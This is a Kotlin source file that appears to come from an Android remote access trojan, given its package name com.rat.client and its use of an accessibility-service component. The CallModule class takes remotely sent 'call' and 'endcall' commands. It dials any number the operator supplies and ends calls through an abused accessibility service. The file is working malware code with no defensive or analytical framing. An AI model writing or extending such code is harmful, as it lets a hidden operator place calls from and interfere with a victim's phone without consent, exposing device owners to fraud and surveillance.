package com.rat.client.module

import android.content.Context
import android.content.Intent
import android.net.Uri
import com.rat.client.admin.AccService
import org.json.JSONObject

class CallModule(private val ctx: Context) : Module {
    override fun commands() = listOf("call", "endcall")

    override suspend fun handle(cmd: String, args: JSONObject): JSONObject {
        return when (cmd) {
            "call" -> {
                try {
                    val num = args.optString("num", "")
                    if (num.isEmpty()) {
                        JSONObject().put("ok", false).put("error", "num required")
                    } else {
                        val i = Intent(Intent.ACTION_CALL,
                            Uri.parse("tel:$num"))
                        ctx.startActivity(i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
                        JSONObject().put("ok", true)
                    }
                } catch (e: Exception) {
                    JSONObject().put("ok", false).put("error", e.message ?: "call error")
                }
            }
            "endcall" -> {
                AccService.needEndCall = true
                JSONObject().put("ok", true).put("msg", "end call requested (needs accessibility)")
            }
            else -> JSONObject().put("ok", false)
        }
    }
}
